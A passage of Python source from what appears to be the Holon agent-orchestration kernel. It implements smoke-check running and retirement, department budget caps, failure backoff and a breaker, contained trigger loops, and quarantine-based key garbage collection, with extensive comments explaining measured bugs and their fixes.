                 "critical": bool(c.get("critical")), "timeout": int(c.get("timeout") or sm.get("timeout_s") or 60),
                 "reason": c.get("reason", ""),
                 # `retired` survives the projection: the runner reads it above, and a field the
                 # projection drops is a field the runner never sees, so the arm is dead code.
                 "retired": bool(c.get("retired")),
                 "retired_reason": c.get("retired_reason") or c.get("reason", ""),
                 "elsewhere": self._check_elsewhere(d, c.get("cmd", ""))} for d, c in found]

    def _check_elsewhere(self, dept: str | None, cmd: str) -> bool:
        """True when the command names paths and NONE of them is inside the department's reach.

        A command naming no path at all is not elsewhere: it is a probe of a service or a binary
        on PATH (`genome doctor`, `curl http://127.0.0.1:20128/v1/models`), and calling that
        "somewhere else" would silence the only checks that watch a department's runtime.
        Measured 2026-11-04 on the live instance closing G14: the first draft answered "outside"
        for a command with no path, so the real A-side failure in the guard's own fixture was
        downgraded to a warning -- this rule over-reaching in exactly the direction it exists to
        prevent. So the shape is: paths were named, and every one of them is somewhere else.

        Derived, not declared, on the same agnostic signal as `reach()`: the department's own
        scope roots. Nothing here names a system or a stack (law 2 and law 10: this derivation
        never says what "somewhere else" is, only that it is not what this department declared).
        """
        roots = [Path(r).expanduser() for r in (self.scope(dept).get("roots") or []) if r]
        if not roots:
            return False   # a department declaring no reach owns nothing to be outside of
        # Scan the command as text, not as tokens: a path hidden inside a quoted script body is
        # still a path. Measured 2026-11-04 against the live corpus: `career-pipeline`'s
        # `apply-job-ashby-import` runs `python3 -c "... expanduser('~/organism/.../apply_job.py')"
        # and `shlex.split` hands the whole body back as ONE token beginning with `import`, so a
        # token scan saw only `/usr/bin/python3` and graded the department's own failing script as
        # "somewhere else". Tokens also lose a quoted path containing a space.
        #
        # Env-var prefixes are expanded before the scan, because the live corpus spells paths that
        # way: measured 2026-11-04, four of `career-pipeline`'s checks name their tree only as
        # `$HOME/<...>`, and a regex that only recognises `/` and `~/` finds NO path in them at
        # all -- so a failing one reads as "a probe, not elsewhere" and stays an A-side critical
        # error. `$HOME` is the only variable the corpus uses, so the expansion is a one-name
        # map; an unknown variable is deliberately NOT substituted, because guessing could move a
        # path we cannot see. (A variable the shell would resolve to a different tree than we do
        # is a case for the command to name the path outright.)
        cmd = cmd or ""
        for name in ("$HOME", "${HOME}"):
            if name in cmd:
                cmd = cmd.replace(name, str(Path.home()))
        raw_paths = re.findall(r"(?:^|[\s'\"=(:;])((?:/|~/)[\w@.+~-]+(?:/[\w@.+~-]+)*/?)", cmd)
        saw_path = False
        for raw in raw_paths:
            try:
                p = Path(raw).expanduser()
            except (RuntimeError, OSError):
                continue   # an unexpandable token is not a path
            saw_path = True
            if any(p == r or r in p.parents for r in roots):
                return False
        return saw_path

    def run_smoke(self, dept: str | None = None) -> list[dict]:
        """Run the smoke checks (as the agent user under isolation: they exercise what agents use), in the
        department's first scope root (else the instance), and remember the results for the gate."""
        results = []
        for c in self.smoke_checks(dept):
            # A RETIRED CHECK IS NOT A FAILING CHECK, AND IT USED TO BE ONE. Twelve blocks in the
            # live estate's own `holon.toml` declare themselves RETIRED or Demoted in their reason
            # field -- "the organism genome contract governs organism pools; this department now
            # lives in the Holon instance" -- and the runner had no concept of that state, so each
            # one still EXECUTED, still failed on paths that no longer exist, and still opened a
            # breaker. MEASURED 2026-11-26: 6 of the 10 failing checks are retired or superseded,
            # and they hold **3,570 refusals** of real ready work. A check whose subject is gone is
            # a row to delete, and until it is deleted it must REPORT as retired rather than
            # execute against a deleted path -- the operator can then see "6 retired" instead of
            # "6 failing" and tell a live fault from a dead check.
            if c.get("retired"):
                results.append({**c, "ok": None, "retired": True, "exit_code": None,
                                "tail": c.get("retired_reason") or c.get("reason") or "",
                                "seconds": 0.0})
                continue
            # writable scope roots only: a department whose only reach is pooled has no root it may
            # write smoke artifacts into, so its checks run in the instance root (the explicit
            # decision R-06 asks for — a pooled root is read-only, never a smoke cwd)
            roots = self.scope(c["dept"])["roots"] if c["dept"] else []
            cwd = next((r for r in roots if Path(r).is_dir()), str(self.home.root))
            started = datetime.now(timezone.utc)
            code, out = self._exec(c["cmd"], cwd, {}, c["timeout"])
            results.append({**c, "ok": code == 0, "exit_code": code, "tail": out.strip()[-600:],
                            "seconds": round((datetime.now(timezone.utc) - started).total_seconds(), 2)})
        if not dept:
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('smoke', ?)",
                                   (json.dumps({"ts": now(), "results": results}),))
        return results

    def smoke_results(self, max_age_min: float | None = None) -> list[dict]:
        """The last smoke results; re-run when older than `max_age_min` (default [smoke] every_min)."""
        raw = self._setting("smoke")
        ts, rows = _smoke_payload(raw)
        age = float(self.config["smoke"]["every_min"] if max_age_min is None else max_age_min)
        fresh = ts and ts > (datetime.now(timezone.utc) - timedelta(minutes=age)).strftime(
            "%Y-%m-%dT%H:%M:%S.%fZ")
        if fresh:
            return rows
        # Read-only mode: the cache is stale or absent and re-running would write it. Running the
        # checks is not the doctor's job when it cannot record them, and a probe that leaves state
        # behind is exactly what `--mode ro` promises not to be (2026-10-30: `holon --home …
        # --mode ro doctor` died at this INSERT on a live instance, so the read-only door closed
        # off the one instrument that says whether the boundary is on). Serve the stale cache --
        # the findings are then labelled, not invented -- and report the staleness to the caller.
        if self.readonly:
            return rows
        return self.run_smoke() if self.smoke_checks() else []

    def smoke_verdict_ts(self) -> str | None:
        """When the smoke results being served were measured, as the cache records it.

        `smoke_results()` either re-runs the checks -- so its answer is as of now -- or serves the
        cache, so its answer is as of `ts`. It returned only the rows, and the one fact that tells
        those two apart was read to decide between them and then dropped. The read-only door is
        where that matters: it serves a stale cache on purpose, and `doctor` is the instrument an
        agent trusts to say how old its own answer is. A caller that cannot date a verdict cannot
        tell a live one from a two-day-old one, and both read as "the live state".
        """
        raw = self._setting("smoke")
        # A timestamp is returned only when it is a STRING: this method's answer is interpolated
        # into the doctor's message, so a numeric `ts` used to reach the operator as
        # "measured at 12345". Same reader as the other two -- see `_smoke_payload`.
        ts, _ = _smoke_payload(raw)
        return ts

    def smoke_blocked(self) -> list[str]:
        """Departments whose agents wait: a critical check of theirs, or one for everyone, failed last time.
        The incident department is never blocked, so it can fix what broke. Uses the cache only: the gate
        never runs commands inside a claim."""
        raw = self._setting("smoke")
        # One reader for the whole family (see `_smoke_payload`): a cache whose `results` is an
        # object rather than a list blocks nobody, rather than raising inside the claim gate.
        # This is the reader an agent's claim goes through, which is why it cannot be the one
        # that assumes the most.
        _, rows = _smoke_payload(raw)
        # A RETIRED CHECK BLOCKS NOBODY. `run_smoke` marks one `ok=None, retired=True`, and this
        # line tested `not r.get("ok")` -- so a check the operator had marked gone was read as a
        # failing critical check, and THIS gate, the one an agent's claim goes through, refused
        # the work. That is the same defect `cli.py`'s printer reproduced until `4904c03` and
        # `doctor.py` reproduced until `873d5af`: the value's truthiness read as the item's state.
        failed = [r for r in rows if r.get("critical") and not r.get("retired")
                  and r.get("ok") is False]
        if not failed:
            return []
        everyone = any(r.get("dept") is None for r in failed)
        slugs = {r.get("dept") for r in failed if r.get("dept")}
        spare = self.config["healing"]["incident_dept"]
        return [d["id"] for d in self.org.depts() if d["slug"] != spare and (everyone or d["slug"] in slugs)]

    # ── budgets: how much work a department may have in flight, and start per day ──
    def budget(self, dept_slug: str | None) -> dict:
        b = {k: v for k, v in self.config.get("budget", {}).items() if k != "dept"}
        if dept_slug:
            for k, v in self.config.get("budget", {}).get("dept", {}).get(dept_slug, {}).items():
                # A CEILING may only be TIGHTENED by a department override. The merge was
                # `dict.update`, so the department's value replaced the organization's, and
                # "last write wins" meant the LAST of the two decided -- the department's. A
                # per-target override that can only ever loosen a shared bound is not an override,
                # it is an escape: the organization sets `[budget] max_running_per_dept = 2` to
                # bound total load across the estate and one department declares 5, so the estate
                # read 5. `min` makes the direction one-way, and `0` needs no special case -- it is
                # the smallest value a ceiling can hold and is already what "no cap" means, so
                # `min(2, 0)` is 0 and the documented escape survives.
                # A SWITCH (`unlimited`, `results_cap_blocks`) is not a ceiling and is replaced
                # outright. `bool` is a SUBCLASS of `int`, so `isinstance(v, bool)` has to be
                # checked explicitly or `min(True, False)` would decide the estate's switches.
                b[k] = v if isinstance(v, bool) or k not in b or isinstance(b[k], bool) \
                    else min(b[k], v)
        _float_keys = {"cost_per_run", "max_usd_per_dept_per_day", "reservation_usd_per_run"}
        return {k: (float(v) if k in _float_keys else int(v)) for k, v in b.items()}

    def budget_usage(self, dept_id: str) -> dict:
        """How much of a department's day is spent: what it STARTED, and what it PRODUCED.

        Two numbers, because they answer two different questions and the answer to one is not
        the answer to the other. Measured live 2026-11-12, last 24 hours:

            tools            8 started,  1 produced a result
            executive        8 started,  2 produced a result
            oss-growth       5 started,  0 produced a result
            career-pipeline  5 started,  5 produced a result
            freelance-agency 2 started,  2 produced a result

        `oss-growth` had 4 crashes and a timeout and produced NOTHING, and its seven scheduled
        operations could not start: the failures had spent the allowance the operations needed.
        The budget is of WORK, so it counts work delivered; the runaway bound is a separate
        ceiling over attempts (see `over_budget`).
        """
        since = (datetime.now(timezone.utc) - timedelta(days=1)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        # NO JOIN, and EVERY COUNT IS INSIDE THE WINDOW.
        #
        # Two mistakes were made here and the doctor caught both, which is the thing this whole
        # series is about. First: a LEFT JOIN on `outputs` MULTIPLIES the run rows, so every
        # count taken over them inflates with the number of outputs per run. Second, and worse:
        # the results count had no date filter at all, so it counted every result the department
        # had EVER produced -- it reported "22 of 12 results delivered" for a department that
        # had delivered 2 in the day. `EXISTS` asks the question per run and answers once, and
        # the window is stated on every count, so the number means what the name says.
        running, today, results = self.wconn.execute(
            "SELECT sum(r.status='running'), sum(r.started_at>?), "
            "sum(CASE WHEN r.started_at>? AND EXISTS (SELECT 1 FROM outputs o WHERE o.run_id=r.id) "
            "THEN 1 ELSE 0 END) "
            "FROM runs r JOIN tasks t ON t.id=r.task_id "
            "WHERE t.dept_id=?", (since, since, dept_id)).fetchone()
        return {"running": running or 0, "runs_last_24h": today or 0, "results_last_24h": results or 0}

    def _claimable_for(self, employee_id: str, stage: str | None, backed: set) -> bool:
        """Does this body have a READY task in its stage that is not backing off?

        The wake is asking the body to wake up. If the only thing waiting for it is a task
        whose runs keep failing, the body wakes, finds the same broken thing, and spends its
        lease again — which is what the backoff exists to prevent. The query mirrors the
        claim's own conditions (stage, not the kernel's script lane) so the wake and the claim
        agree on what is claimable.
        """
        # `stage` IS ONE STAGE, A STRING -- not a list of stages. Iterating it yielded its
        # CHARACTERS, so the query asked for stages IN ('r','e','s','e','a','r','c','h') and
        # found none: the guard meant to stop pointless wakes stopped EVERY wake, and the
        # instance dispatched nothing at all while every other guard read green.
        #
        # Measured live 2026-11-12, twice in one change: first the alias was missing
        # (`t.lane` with no `t`), and then this. Both failures were SILENT -- the dispatch
        # died, the schedule stayed live, the clock kept ticking, and the only evidence was a
        # line in a log nobody reads. That is the finding this audit is about.
        stages = [stage] if stage else [s for s in (self.org.employee(employee_id).get("stages") or ()) if s]
        if not stages:
            return False
        # The table is ALIASED, because the query names `t.lane` and an unaliased `FROM tasks`
        # has no `t`. Measured 2026-11-12: this shipped without the alias, so every wake
        # dispatch died with `OperationalError: no such column: t.lane` — 244 times in the
        # dispatch log, and the symptom the operator saw was NOTHING: the clock still ticked,
        # the schedule still read as live, and the only evidence was a line in a log nobody
        # reads. The instance was silently dead for an hour with every guard green.
        # AND THE CONDITIONS THAT MAKE IT CLAIMABLE *BY THIS BODY*, WHICH THE DOCSTRING ABOVE
        # PROMISED AND THE QUERY DID NOT APPLY. It asked only "is there a ready task in this stage
        # that is not backing off" -- no department, no assignee, no live parent -- so on an estate
        # with 958 ready tasks in one department it answered True for a body whose own department
        # held nothing it could reach. `narrowed` then read True, the breaker arm never fired, and
        # the refusal said "no claimable work" for a body the breaker was holding.
        #
        # MEASURED 2026-11-24: 21 of 47 stalled wakes had unassigned ready work in their OWN
        # department and stage, and every one was refused "no claimable work"; the one traced by
        # hand (a probation executor with a ready `improvement` execute stage in her own department)
        # held that stage in `backed_off()`, so the true sentence was the breaker's. A reader that
        # answers a DIFFERENT question than the writer records is this ledger's most frequent
        # defect, and here it also suppressed the sentence that would have named the cause.
        _who = self.org.employee(employee_id)
        _dept = (_who or {}).get("dept_id")
        # `emp:<id>` is the ref the claim's own query binds for `t.approver` and `t.assignee`;
        # the employee row carries no `ref` column, so reading one there yielded None.
        _ref = f"emp:{employee_id}"
        _classes = (_who or {}).get("task_classes") or []
        rows = self.wconn.execute(
            "SELECT t.id, t.task_class FROM tasks t WHERE t.status='ready' AND t.stage IN ("
            + ",".join("?" * len(stages)) + ") "
            "AND NOT (t.lane='script' AND t.stage='execute') "
            "AND EXISTS (SELECT 1 FROM tasks w WHERE w.id=t.parent_id "
            "            AND w.status NOT IN ('done','failed','cancelled')) "
            "AND (t.assignee IS NULL OR t.assignee=?) "
            "AND (t.dept_id=? OR t.dept_id IS NULL OR t.stage='verify') "
            "AND (t.stage<>'approve' OR t.approver=?) "
            # AND NO CLASS GATE WHEN THE BODY DECLARES NONE, because the claim's own query omits
            # the clause in that case; `IN ()` is a syntax error and an empty `task_classes` means
            # "any class" rather than "no class".
            + ("AND (t.task_class IS NULL OR t.task_class IN ("
               + ",".join("?" * len(_classes)) + "))" if _classes else ""),
            [*stages, _ref, _dept, _ref, *_classes] if _classes else
            [*stages, _ref, _dept, _ref]).fetchall()
        return any(r[0] not in backed for r in rows)

    def backed_off(self) -> list[str]:
        """Stages whose runs keep failing wait before the next try: 10 min after reaching the incident
        threshold, doubling with every further failure, at most a day. Retrying a broken harness at
        every wake fixes nothing; the incident does."""
        n0 = int(self.config["healing"]["run_failures_for_incident"])
        out = []
        # THE CLASS-AWARE BREAKER REPLACES THIS LADDER; THE LADDER IS THE FALLBACK FOR AN UNARMED
        # BREAKER. The objective this serves (clause 3) says the breaker replaces the class-blind
        # time ladder, and the two have been running side by side: the ladder computes a set and the
        # breaker computes a set, and `backed_off()` unions them.
        #
        # MEASURED LIVE 2026-11-23: the ladder returned 150 subjects and **all 150 were already in
        # the breaker's `gated_task_ids`** -- it contributed nothing a reader could not get from the
        # breaker, while carrying its own rule (10 min doubling to a day, same base for every class,
        # blind to what kind of subject it is holding). So the union was not belt-and-braces; it was
        # one mechanism's answer with a second, blinder mechanism's answer mixed in, and the refusal
        # text had to guess which produced a given id.
        #
        # The ladder is kept, not deleted, because `healing.breaker_enabled` defaults to FALSE: with
        # the breaker unarmed (`work.breaker is None`) this is the only back-off there is, and
        # dropping it would let every broken harness be retried at every wake. Which of the two is
        # consulted is now one decision rather than an accident of unioning.
        if self.work.breaker is not None:
            from holon.execution import breaker as _bk
            for t in _bk.gated_task_ids(self.wconn):
                if t not in out:
                    out.append(t)
            return out
        # The unit is the JOB, not the stage. A stage that runs and fails is retried as a NEW stage
        # (`_retry_or_fail`), so counting per stage put every failure in a bucket of one and the
        # back-off never engaged — and with `max_attempts` at 2 and the threshold at 3, the
        # INCIDENT never opened either. A command that fails every night ended its work `failed`
        # and told nobody. Grouped by the work and the stage: the same job, the same stage, failing.
        for r in self.wconn.execute(
                "SELECT max(r.task_id) AS task_id, count(*) AS n, max(r.ended_at) AS last FROM runs r "
                "JOIN tasks t ON t.id=r.task_id WHERE r.status='failed' AND t.status='ready' "
                "GROUP BY t.parent_id, t.stage HAVING n>=?", (n0,)).fetchall():
            wait = min(timedelta(minutes=10) * 2 ** (r["n"] - n0), timedelta(days=1))
            if r["last"] and datetime.strptime(r["last"], "%Y-%m-%dT%H:%M:%S.%fZ").replace(tzinfo=timezone.utc) \
                    + wait > datetime.now(timezone.utc):
                out.append(r["task_id"])
        # (The breaker's gated subjects are handled at the top now: when it is armed this whole
        # ladder is skipped, so there is nothing to union here.)
        return out

    def unlimited(self) -> bool:
        """`[budget] unlimited` (R3): every RUN and SPAWN ceiling is lifted, and the breaker stays.

        The ceilings are a runaway bound, and the breaker is what tells a runaway from a hard task.
        With this on, `over_budget()` and `script_spawn_cap()` report nothing -- but `backed_off()`
        and `smoke_blocked()` are untouched, so a gated subject is still excluded from the claim and
        a refusal still names the mode that stopped it.

        Default FALSE, and it stays false: the heartbeat imports the working tree, so a flag nobody
        tested must not start lifting ceilings on the next tick. Enabling it is a Chair act.
        """
        return self.config.get("budget", {}).get("unlimited") is True

    def script_spawn_cap(self) -> int:
        """How many script stages may be in flight at once (`[budget] script_spawn_cap`).

        0 means NO CAP -- the default, and what `unlimited` reports so the ceiling is lifted rather
        than set to a number that would still bind. A tested version of this feature once returned a
        real cap the tick never read; the guard that caught it asserts the tick consults this.
        """
        if self.unlimited():
            return 0
        # DEFAULT 8, NOT 0. `0` is the operator's explicit "unbounded", so a default of 0 would
        # mean an instance that declares nothing silently loses the bound -- the fail-open
        # direction this must not go. The default is a real number.
        default = 8
        cap = self.config.get("budget", {}).get("max_script_spawns_per_tick", default)
        try:
            return max(0, int(cap))
        except (TypeError, ValueError):
            # THE DEFAULT, NOT 0. `0` is the operator's explicit "unbounded", so a typo that
            # returned 0 silently LIFTED the bound -- the fail-open direction this method exists
            # to prevent. MEASURED 2026-11-25 (Hydrogen round 4): "eight" returned 0.
            return default

    def over_budget(self) -> list[str]:
        """Departments at a cap: their stages wait on the board until the department is under it again.

        THREE ceilings, each with its own meaning, because "how much work may this department
        do in a day" and "how many times may it try" are different questions:

          max_running_per_dept       -- bodies working at once. A cap BELOW the number of bodies
                                       is not a bound, it is an exclusion: while one body worked,
                                       the whole department was shut out, and the only symptom
                                       was the same line a department with no work prints.
          max_results_per_dept_per_day -- runs that PRODUCED A RESULT. The budget of work.
          max_runs_per_dept_per_day  -- runs STARTED. The runaway bound.

        A cap of n permits n: a department sitting exactly AT its allowance is not over it. The
        last run it was allowed is the one that takes it TO the cap, not past it.

        `max_results_per_dept_per_day` falls back to `max_runs_per_dept_per_day` when it is not
        set, so an instance that declares only the old key behaves exactly as it did.

        **`[budget] results_cap_blocks` (2026-11-16) separates the three by what they are FOR.**
        Concurrency and attempts are runaway bounds: a department past either is spending without
        delivering, and blocking it is the whole point. The results ceiling is a different animal --
        a department sitting AT it has SUCCEEDED, and blocking it there stops work that is going
        well. Measured on the live instance that motivated this: `executive` had delivered its 12
        of 12 and had **109 ready stages waiting**, and `community-loo` was at 40 of 12 with 52
        waiting -- two departments shut out of their own work by their own success. So the results
        ceiling can be made advisory without touching the other two: `results_cap_blocks = false`
        leaves the ceiling in place as a thing to REPORT and takes it out of this set. It defaults
        to `true`, which is exactly the behaviour every instance had before the key existed, so an
        instance that declares nothing changes nothing.
        """
        out = []
        for d in self.org.depts():
            cap = self.budget(d["slug"])
            attempts = cap.get("max_runs_per_dept_per_day") or 0
            results = cap.get("max_results_per_dept_per_day") or attempts
            # An ABSENT key means today's behaviour: the results ceiling blocks. A present key is
            # obeyed, so `false` is expressible -- the same rule the other 0-means-unset dials
            # follow, and for the same reason: the operator's setting is theirs.
            blocks = bool(cap.get("results_cap_blocks", True))
            caps_results = results if blocks else 0
            pol, allowance = self._cumulative_budget(d["slug"])
            if not (cap.get("max_running_per_dept") or attempts or caps_results or pol is not None):
                continue
            use = self.budget_usage(d["id"])
            if (cap.get("max_running_per_dept") and use["running"] >= cap["max_running_per_dept"]) or \
                    (caps_results and use["results_last_24h"] >= caps_results) or \
                    (attempts and use["runs_last_24h"] >= attempts):
                out.append(d["id"])
                continue
            if pol is not None:
                from holon.execution.budget import BudgetAdmissionError
                try:
                    self.budget_ledger.check_admission(f"dept:{d['slug']}", pol, incoming=allowance)
                except BudgetAdmissionError:
                    out.append(d["id"])
        # R3: with the ceilings lifted, no department is over a cap it no longer has. The breaker is
        # a separate mechanism and is deliberately NOT consulted here -- it gates subjects, not
        # departments, and folding the two together is what made the first version of this unsafe.
        return [] if self.unlimited() else out

    # ── telling the Chair: one message per heartbeat about what newly needs them ──

    @staticmethod
    def _cadence(cron: str | None) -> str:
        from holon.execution import digest
        return digest.cadence(cron, Kernel._per_day)

    def _approve_line(self, e) -> str:
        from holon.execution import digest
        return digest.approve_line(self, e, per_day_fn=Kernel._per_day)

    def _schedule_name(self, sid: str) -> str:
        from holon.execution import digest
        return digest.schedule_name(self, sid, per_day_fn=Kernel._per_day)

    def _incident_line(self, e) -> str:
        from holon.execution import digest
        return digest.incident_line(self.wconn, e)

    def pending_for_chair(self, since_seq: int) -> list[str]:
        from holon.execution import digest
        return digest.pending_for_chair(self, since_seq, per_day_fn=Kernel._per_day)

    def digest_rows(self, since_seq: int) -> list[dict]:
        from holon.execution import digest
        return digest.digest_rows(self, since_seq, per_day_fn=Kernel._per_day)

    def _pending_messages(self) -> list[str]:
        from holon.execution import digest
        return digest.pending_messages(self.wconn)

    def _setting(self, key: str) -> str | None:
        r = self.wconn.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return r[0] if r else None

    def notify(self) -> dict | None:
        from holon.execution import digest
        return digest.notify(self, run_fn=subprocess.run)

    def _deliver(self) -> list[str]:
        from holon.execution import digest
        return digest.deliver(self, run_fn=subprocess.run)

    def _aged_approvals(self) -> list[dict]:
        from holon.execution import digest
        return digest.aged_approvals(self)

    def triggers(self, swept: list[dict] | None = None) -> list[dict]:
        """Every feedback loop, one at a time, each contained (2026-11-15).

        This was a bare chain of seventeen calls, and eight of them had no error handling of their own.
        A raise in any one skipped every actuator after it -- four of them ran AFTER `_doctor`, the
        backup among them -- and then skipped the schedule firing that follows this call in `tick()`.
        So a single wrong line in one check stopped the heartbeat entirely: no dispatch, no backup,
        no gc. Measured 2026-11-14, when exactly that happened and `holon-tick.service` began exiting
        1 every two minutes: the kernel was down and could not open an incident about itself, and its
        own summary line still read normal.

        Each loop is contained now. A failure is recorded in the return value -- so the tick's report
        says how many loops failed, not merely how many fired -- and an incident is opened for it,
        because a loop that stops running is the one failure no other sensor can see.
        """
        out: list[dict] = []
        failed: list[str] = []

        def run(name: str, fn) -> None:
            try:
                got = fn()
                if got:
                    out.extend(got)
            except Exception as e:                      # one loop must not stop the others
                failed.append(name)
                out.append({"trigger": name, "error": f"{type(e).__name__}: {e}"})
                try:
                    self._incident(f"Incident: the {name} loop failed",
                                   f"`{name}` raised {type(e).__name__}: {e}\n\nEvery loop after it in "
                                   f"`triggers()` still ran -- the chain is contained -- but this one did "
                                   f"nothing this tick. The traceback is in the journal for the "
                                   f"heartbeat unit.")
                except Exception as e2:                 # an incident path that fails is not worth dying for
                    out.append({"trigger": f"{name} (incident)", "error": f"{type(e2).__name__}: {e2}"})

        for name, fn in (("incidents", lambda: self._incidents(swept or [])),
                         ("failure incidents", self._resolve_failure_incidents),
                         ("recurring findings", self._recurring_findings),
                         ("rubric", self._lint_health),
                         ("build regression", self._build_regression),
                         ("guards", self._guard_triggers),
                         ("invariants", self._invariant_triggers),
                         ("probation reviews", self._probation_reviews),
                         ("department retros", self._department_retros),
                         ("evolution intake", self._evolution_intake),
                         ("doctor", self._doctor),
                         # AN AGED APPROVAL ASKS, rather than sitting `open` with no stage that
                         # says anything. Hooked AFTER `_doctor` so the chain keeps its order and
                         # this loop acts on the number `graph.approval_stale` already reports --
                         # one threshold, one reader that acts, so they cannot disagree.
                         ("aged approvals", self._aged_approvals),
                         ("backup", self._backup),
                         ("keys gc", self._keys_gc),
                         ("expiry", self._memory_expiry),
                         ("playbook refinements", self._playbook_refinements),
                         ("objective reviews", self._objective_reviews)):
            run(name, fn)
        self._trigger_failures = failed
        return out

    def _memory_expiry(self) -> list[dict]:
        """Quarantine aged decaying memory items (F4 of the tandem audit).

        The immune system's reach over the substrate where outdated views live. It is a REPORT: the
        sweep returns what it quarantined and the tick shows it, and nothing opens because memory
        shrank -- shrinking is the point. A raise is contained by `triggers()` like every other loop,
        which is the only failure mode worth an incident.

        Quarantine, not deletion (the G9 ruling): `Memory.expire_stale` sets `superseded_by='expired'`
        and `Memory.restore` lifts it, so an unattended sweep is reversible by construction.
        """
        days = int(self.config["memory"].get("expire_days", 0) or 0)
        if not days:
            return []
        got = self.memory.expire_stale(days=days)
        if not got:
            return []
        return [{"trigger": "expiry", "quarantined": len(got),
                 "oldest": min(i["valid_from"] for i in got)[:10]}]

    def _keys_gc(self) -> list[dict]:
        """Every `[healing] keys_gc_every_h`, quarantine the orphan Chair key files (O-1's completion).

        `holon keys gc` existed with no automatic caller, so the live instance accumulated 127 orphan
        key files — one per scratch instance ever stood up — and nothing swept them. This is
        `_backup`'s precedent exactly: gate on an interval, stamp a `keys_gc_ts` setting, run when due.

        Quarantine, never unlink: `keys.apply(force=False)` moves the orphans to `keys.quarantine/`
        beside the live dir, so a recovery is a `mv`. An unattended sweep that deletes a key a live
        instance still uses would lock the Chair out, and the kernel's only liveness signal is the
        local instance — so the sweep keeps what it cannot prove is dead, and `force` (the Chair's call)
        stays out of the heartbeat.
        Off by default: a fresh install has no orphans and needs no sweep; the interval is the Chair's.
        """
        h = int(self.config["healing"].get("keys_gc_every_h", 0) or 0)
        if not h:
            return []
        last = self._setting("keys_gc_ts")
        if last and last > (datetime.now(timezone.utc) - timedelta(
                hours=h)).strftime("%Y-%m-%dT%H:%M:%S.%fZ"):
            return []
        from holon.integrity import keys
        try:
            p = keys.plan(self)
            orphans = p.get("orphans") or []
        except Exception:
            return []                       # a key dir we cannot read is not worth an incident
        if not orphans:
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('keys_gc_ts', ?)", (now(),))
            return []
        try:
            out = keys.apply(self, p)       # quarantine, never force
        except Exception:
            return []
        with write_txn(self.wconn):
            self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('keys_gc_ts', ?)", (now(),))
        return [{"trigger": "keys_gc", "quarantined": len(out.get("removed") or []),
                 "kept": len(out.get("kept") or [])}]

    # ── the playbook loop: protocols and rubrics improve from their own evidence ──
    def playbook_evidence(self, name: str, dept_id: str, version: int, since: str = "") -> dict:
        """What the runs under one version of a playbook show: runs, verifier failures, rubric passes a
        verifier then failed (disagreements), and each criterion's mean probability of being met."""
        runs = [dict(r) for r in self.wconn.execute(
            "SELECT * FROM tasks WHERE stage IS NULL AND playbook=? AND playbook_version=? AND dept_id=? AND "
            "created_at>? ORDER BY created_at", (name, version, dept_id, since))]
        ids = [r["id"] for r in runs]
        marks = ",".join("?" * len(ids)) or "''"
        fails = [dict(r) for r in self.wconn.execute(
            f"SELECT v.parent_id, o.body FROM tasks v JOIN outputs o ON o.task_id=v.id WHERE v.stage='verify' AND "
            f"v.outcome='fail' AND v.parent_id IN ({marks})", ids)]
        judged_pass = {r[0] for r in self.wconn.execute(
            f"SELECT entity_id FROM events WHERE entity='task' AND note LIKE 'rubric pass%' AND entity_id IN ({marks})",
            ids)}
        criteria = [dict(r) for r in self.wconn.execute(
            "SELECT criterion, avg(p) AS mean, count(*) AS n, sum(passed) AS passed FROM judgments WHERE playbook=? "
            "AND version=? AND created_at>? GROUP BY criterion ORDER BY mean", (name, version, since))]
        learned, notes = [], []
        for r in runs:  # what the runs themselves taught: executors' learnings and proposals, verifiers' notes
            ex = self.work.last_execute_output(r["id"])
            body = (ex or {}).get("body") or {}
            for x in (body.get("learnings") or []) + (body.get("proposals") or []):
                text = x if isinstance(x, str) else x.get("content") or f"{x.get('title', '')}: {x.get('intent', '')}"
                learned.append(f"{r['id']}: {text}")
            for s in self.work.stages(r["id"], "verify", "done"):
                o = self.work.output(s["id"])
                if o:
                    notes.append(f"{r['id']} ({s['outcome']}): {o['body'].get('note', '')}")
        gold = self.work.gold_standard(runs[-1]) if runs else None
        return {"runs": len(runs), "done": sum(r["status"] == "done" for r in runs), "learned": learned,
                "verifier_notes": notes, "gold": gold,
                "failed": sum(r["status"] == "failed" for r in runs),
                "verify_fails": [{"work": f["parent_id"], "note": json.loads(f["body"]).get("note", "")} for f in fails],
                "disagreements": sorted(judged_pass & {f["parent_id"] for f in fails}), "criteria": criteria,
                "last": runs[-1] if runs else None}

    def _playbook_refinements(self) -> list[dict]:
        """Each playbook in use gets refinement work when its evidence calls for it: a verifier failed a
        run, the judge and a verifier disagreed, a criterion keeps scoring below the bar, or enough runs
        have accumulated to consolidate. A task class with enough verified results and no playbook gets one
        written. The work goes through the full pipeline; the change lands only once verified."""
        # The playbook refinement bar is about the kernel's own accumulating evidence, not about
        # one lane's calibration, so it keeps the configured `pass_p` deliberately.
        c, bar = self.config["playbooks"], float(self.decider.cfg["pass_p"])
        out = []
        for name, dept_id in self.wconn.execute(
                "SELECT DISTINCT playbook, dept_id FROM tasks WHERE stage IS NULL AND playbook IS NOT NULL").fetchall():
            slug = self._dept_slug(dept_id)
            pb = playbooks.read(self.skills, slug, name) if slug else None
            if not pb:
                continue
            title = f"Refine playbook: {name}"
            last = self.wconn.execute("SELECT max(created_at) FROM tasks WHERE stage IS NULL AND title=?",
                                      (title,)).fetchone()[0] or ""
            if self._incident_open(title):
                continue
            ev = self.playbook_evidence(name, dept_id, pb["version"], last)
            why = []
            if ev["verify_fails"]:
                why.append(f"{len(ev['verify_fails'])} run(s) failed verification")
            if ev["disagreements"]:
                why.append(f"the rubric judge passed {len(ev['disagreements'])} run(s) a verifier failed: the rubric "
                           "misses what matters")
            weak = [x for x in ev["criteria"] if x["n"] >= int(c["min_judged"]) and x["mean"] < bar]
            if weak:
                why.append(f"{len(weak)} criterion(s) average below {bar}")
            if ev["runs"] >= int(c["refine_after"]):
                why.append(f"{ev['runs']} runs on v{pb['version']} to consolidate")
            if why:
                out.append(self._refinement(title, name, slug, pb, ev, why))
        for slug, task_class, n in self._unwritten_class_playbooks():
            out.append(self._refinement(f"Write playbook: {playbooks.for_class(task_class)}",
                                        playbooks.for_class(task_class), slug, None,
                                        {"task_class": task_class, "verified": n},
                                        [f"{n} verified results in class {task_class} and no playbook yet"]))
        return [o for o in out if o]

